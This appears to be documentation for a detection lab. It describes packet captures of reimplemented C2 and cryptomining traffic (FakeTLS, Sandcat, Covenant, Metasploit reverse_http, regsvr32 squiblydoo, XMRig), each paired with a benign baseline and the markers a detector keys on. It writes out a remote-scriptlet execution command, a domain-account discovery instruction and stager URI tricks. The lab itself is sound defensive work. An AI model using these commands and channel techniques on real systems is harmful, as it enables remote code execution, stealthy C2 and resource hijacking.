# Mechanism: FakeTLS, a C2 channel that impersonates TLS 1.3

**Who is who:** the client is the `generator` service (198.51.100.35), the FakeTLS implant reimplemented from `client.c` (or a real TLS client in tls-benign); the server is the `victim` service (198.51.100.34), the FakeTLS C2 server reimplemented from `server.go` (or a real TLS 1.2 server). Both reimplement raykaryshyn/FakeTLS at commit `a8895ce`; no binary of the tool runs and its source is not copied here.

```mermaid
sequenceDiagram
  participant I as Implant (generator, client.c)
  participant C as C2 server (victim, server.go)
  I->>C: ClientHello 16 03 01, SNI from a fixed list
  C-->>I: ServerHello (random fields), CCS, 4 fixed-length app data records
  I->>C: CCS and a fake Finished
  I->>C: app data, RC4 of an inert command
  C-->>I: app data, RC4 of a fixed reply
```

FakeTLS dresses a C2 channel as TLS 1.3 without doing TLS: the handshake records have TLS headers and plausible fields, but no key is agreed, the "encrypted" handshake messages are fixed-length random bytes, and the application data is RC4 under a hard-coded key ([T1001.003](https://attack.mitre.org/techniques/T1001/003/)). The fields `server.go` fills with `rand.Read` are random on the wire: a lab that zero-filled them (the first US26 batch-3 trace) got a rule written on the zeros, which the `fidelity` entries in `expect.json` now catch.

## faketls.pcap
Roles: client = generator, server = victim

```mermaid
sequenceDiagram
  participant I as Implant (generator)
  participant C as C2 server (victim)
  I->>C: ClientHello, record 16 03 01, TLS 1.3 suites 13 02, 13 03, 13 01
  C-->>I: ServerHello 16 03 03 00 7a, random, session id and key_share random, suite 13 02
  C-->>I: CCS, app data of 0x17, 0x343, 0x119 and 0x45 bytes
  I->>C: CCS, fake Finished
  loop 2 inert commands
    I->>C: app data, RC4 of id or hostname
    C-->>I: app data, RC4 of a fixed string, nothing executed
  end
```

Each wire marker has a fidelity entry that cites the line of `server.go` or `client.c` it comes from. Real capture of the reimplementation.

## tls-benign.pcap
Roles: client = generator, server = victim

```mermaid
sequenceDiagram
  participant B as Client (generator)
  participant S as TLS 1.2 server (victim)
  loop 3 sessions
    B->>S: ClientHello, SNI www.example.invalid
    S-->>B: ServerHello, Certificate, key exchange
    B->>S: encrypted GET
    S-->>B: encrypted 200
  end
```

A real TLS 1.2 session on the same port: a real Certificate and real key exchange. Real capture.

## sandcat.pcap
Roles: client = generator, server = victim

```mermaid
sequenceDiagram
  participant A as Sandcat agent (generator)
  participant C as Caldera-stub C2 (victim:8888)
  loop 4 beacons
    A->>C: POST /beacon, base64(JSON) profile, UA Chrome/60.0.3112.113
    C-->>A: base64(JSON) instruction (base64 of "net user /domain")
    A->>C: POST /beacon, base64(JSON) results (inert account list)
  end
```

Caldera Sandcat HTTP C2 ([T1087.002](https://attack.mitre.org/techniques/T1087/002/) over HTTP): the agent POSTs base64(JSON) profiles to /beacon with Caldera's default Sandcat User-Agent and returns an inert canned domain-account listing. The detector keys on POST /beacon, the Chrome/60.0.3112.113 User-Agent and the base64(JSON) body. Fidelity entries cite sandcat.go (the User-Agent) and contact/api.go (API_BEACON = "/beacon"). The batch-3 g3-http-c2 caldera payloads had sent Go-http-client/1.1 (the header was never set); this reimplementation sends the Chrome/60 string the source sets, and the fidelity entry catches the difference. Inert: nothing is executed. Real capture of the reimplementation.

## sandcat-benign.pcap
Roles: client = generator, server = victim

```mermaid
sequenceDiagram
  participant B as Client (generator)
  participant C as C2-stub server (victim:8888)
  loop normal browsing
    B->>C: GET / , /index.html, /favicon.ico (Firefox UA)
    C-->>B: 200
  end
```

Normal HTTP browsing of the same server: no /beacon, no Sandcat User-Agent. Must not trigger the Sandcat rule. Real capture.

## covenant.pcap
Roles: client = generator, server = victim

```mermaid
sequenceDiagram
  participant G as Grunt (generator)
  participant V as Covenant listener (victim:80)
  G->>V: GET /en-us/index.html, Cookie ASPSESSIONID + SESSIONID=1552332971750
  V-->>G: 200
  G->>V: GET /en-us/docs.html (stage 2)
  V-->>G: 200
  G->>V: POST /en-us/index.html, body i=a19ea2...
  V-->>G: 200
```

Covenant GruntHTTP ([T1104](https://attack.mitre.org/techniques/T1104/) Multi-Stage Channels) DefaultHttpProfile: multi-stage GET /en-us/*.html, the default Cookie, and the default POST body prefix. The detector keys on the /en-us/*.html URIs, the Chrome/41.0.2228.0 User-Agent, the ASPSESSIONID + SESSIONID cookie and the body prefix i=a19ea2.... Fidelity entries cite DefaultHttpProfile.yaml. Bodies are inert base64. Real capture of the reimplementation.

## msf-http.pcap
Roles: client = generator, server = victim

```mermaid
sequenceDiagram
  participant S as reverse_http stager (generator)
  participant V as static web C2 (victim:80)
  loop 3 stager requests
    S->>V: GET /C96QY, Via proxy.cdn.invalid (checksum8 92, 5 base64url chars)
    V-->>S: 200
  end
```

Metasploit reverse_http stager ([T1665](https://attack.mitre.org/techniques/T1665/) Hide Infrastructure): the stager's first request is a GET whose URI checksum8 equals 92 (URI_CHECKSUM_INITW / INITN) and whose length is at least URI_CHECKSUM_MIN_LEN = 5. The Via / X-Forwarded-For headers stand for the proxy the operator hides the real C2 behind. The default User-Agent is Rex::UserAgent.random (randomised), not a marker — the reliable marker is the URI checksum. The batch-3 bundle used /aaa9, which has checksum8 92 but only 4 characters (below URI_CHECKSUM_MIN_LEN, so generate_uri_checksum would raise on it); this lab uses /C96QY (5 chars, checksum8 92), and the length_min fidelity entry catches a regression. Fidelity entries cite uri_checksum.rb. Real capture of the reimplementation.

## regsvr32.pcap
Roles: client = generator, server = victim

```mermaid
sequenceDiagram
  participant R as regsvr32 (generator)
  participant V as web server (victim:80)
  R->>V: GET /backdoor.sct (UA Microsoft BITS/7.8)
  V-->>R: 200 INERT scriptlet/registration XML
```

regsvr32 remote COM scriptlet / squiblydoo ([T1218.010](https://attack.mitre.org/techniques/T1218/010/)): regsvr32 /i:http://server/backdoor.sct scrobj.dll fetches a remote .sct over HTTP. The detector keys on the GET of a .sct and the <scriptlet><registration> XML in the response, which nginx serves INERT (it only sets a marker string; nothing runs). This is a documented-technique reproduction (LOLBAS), not a specific tool's bytes, so it carries no fidelity block. Real capture.

## http-benign.pcap
Roles: client = generator, server = victim

```mermaid
sequenceDiagram
  participant B as Browser (generator)
  participant V as web server (victim:80)
  loop normal browsing
    B->>V: GET /, /index.html, CSS, /search, /api, POST /account/login
    V-->>B: 200
  end
```

Normal HTTP browsing of the nginx web victim: none of the Sandcat, Covenant, Metasploit or regsvr32 markers. The shared same-protocol benign baseline for the HTTP C2 families. Must not trigger any HTTP C2 rule. Real capture.

## xmrig.pcap
Roles: client = generator, server = victim

```mermaid
sequenceDiagram
  participant M as miner (generator)
  participant P as pool stub (victim:3333)
  M->>P: {"method":"login","params":{"agent":"XMRig/6.21.0 ...",...}}
  P-->>M: {"result":{"job":{...}}}
  M->>P: {"method":"submit","params":{"nonce":"...","result":"..."}}
  P-->>M: {"result":{"status":"OK"}}
  M->>P: {"method":"keepalived",...}
```

XMRig cryptomining over Stratum ([T1496](https://attack.mitre.org/techniques/T1496/) Resource Hijacking): login with the agent string XMRig/<version>, share submits (nonce 8-hex, result 64-hex) and keepalived. The detector keys on the XMRig agent string and the login/submit/keepalived methods. Fidelity entries cite Client.cpp (the methods) and Platform_unix.cpp (the agent string). Mines nothing; nonces/results are inert. Real capture of the reimplementation.

## xmrig-benign.pcap
Roles: client = generator, server = victim

```mermaid
sequenceDiagram
  participant C as Client (generator)
  participant P as JSON-RPC stub (victim:3333)
  loop generic calls
    C->>P: {"method":"ping|status|get_info|version"}
    P-->>C: {"result":{...}}
  end
```

Generic JSON-RPC on the same port: no XMRig agent, no login/submit/keepalived. Must not trigger the mining rule. Real capture.

## References

- [MITRE ATT&CK T1001.003: Protocol or Service Impersonation](https://attack.mitre.org/techniques/T1001/003/)
- [raykaryshyn/FakeTLS server.go at a8895ce](https://github.com/raykaryshyn/FakeTLS/blob/a8895ce19251b648d2e215c9b960f34e03f7be2a/server.go)
- [raykaryshyn/FakeTLS client.c at a8895ce](https://github.com/raykaryshyn/FakeTLS/blob/a8895ce19251b648d2e215c9b960f34e03f7be2a/client.c)

- [MITRE ATT&CK T1087.002: Account Discovery: Domain Account](https://attack.mitre.org/techniques/T1087/002/)
- [MITRE ATT&CK T1104: Multi-Stage Channels](https://attack.mitre.org/techniques/T1104/)
- [MITRE ATT&CK T1665: Hide Infrastructure](https://attack.mitre.org/techniques/T1665/)
- [MITRE ATT&CK T1218.010: System Binary Proxy Execution: Regsvr32](https://attack.mitre.org/techniques/T1218/010/)
- [MITRE ATT&CK T1496: Resource Hijacking](https://attack.mitre.org/techniques/T1496/)
- [mitre/sandcat gocat/sandcat.go at 1a68819](https://github.com/mitre/sandcat/blob/1a688193ede137bb62d99084823fefd06d7f3e7d/gocat/sandcat.go) — the default Sandcat User-Agent
- [mitre/sandcat gocat/contact/api.go at 1a68819](https://github.com/mitre/sandcat/blob/1a688193ede137bb62d99084823fefd06d7f3e7d/gocat/contact/api.go) — API_BEACON = "/beacon"
- [cobbr/Covenant DefaultHttpProfile.yaml at 15b1fad](https://github.com/cobbr/Covenant/blob/15b1fad37f29affb75c4652566d0123c20d5afd9/Covenant/Data/Profiles/DefaultHttpProfile.yaml) — GruntHTTP default URIs/cookie/body
- [rapid7/metasploit-framework uri_checksum.rb at e5ae2aa](https://github.com/rapid7/metasploit-framework/blob/e5ae2aa5121bcc419b131c3ed38cdbe8a6de7764/lib/rex/payloads/meterpreter/uri_checksum.rb) — URI_CHECKSUM_INITW=92, URI_CHECKSUM_MIN_LEN=5
- [xmrig/xmrig Client.cpp at 05dd6dc](https://github.com/xmrig/xmrig/blob/05dd6dcc406799ba21914c2384f51cb2d59b45ce/src/base/net/stratum/Client.cpp) — Stratum login/submit/keepalived
- [xmrig/xmrig Platform_unix.cpp at 05dd6dc](https://github.com/xmrig/xmrig/blob/05dd6dcc406799ba21914c2384f51cb2d59b45ce/src/base/kernel/Platform_unix.cpp) — createUserAgent (XMRig/<ver>)
- [LOLBAS Regsvr32](https://lolbas-project.github.io/lolbas/Binaries/Regsvr32/) — squiblydoo remote scriptlet technique
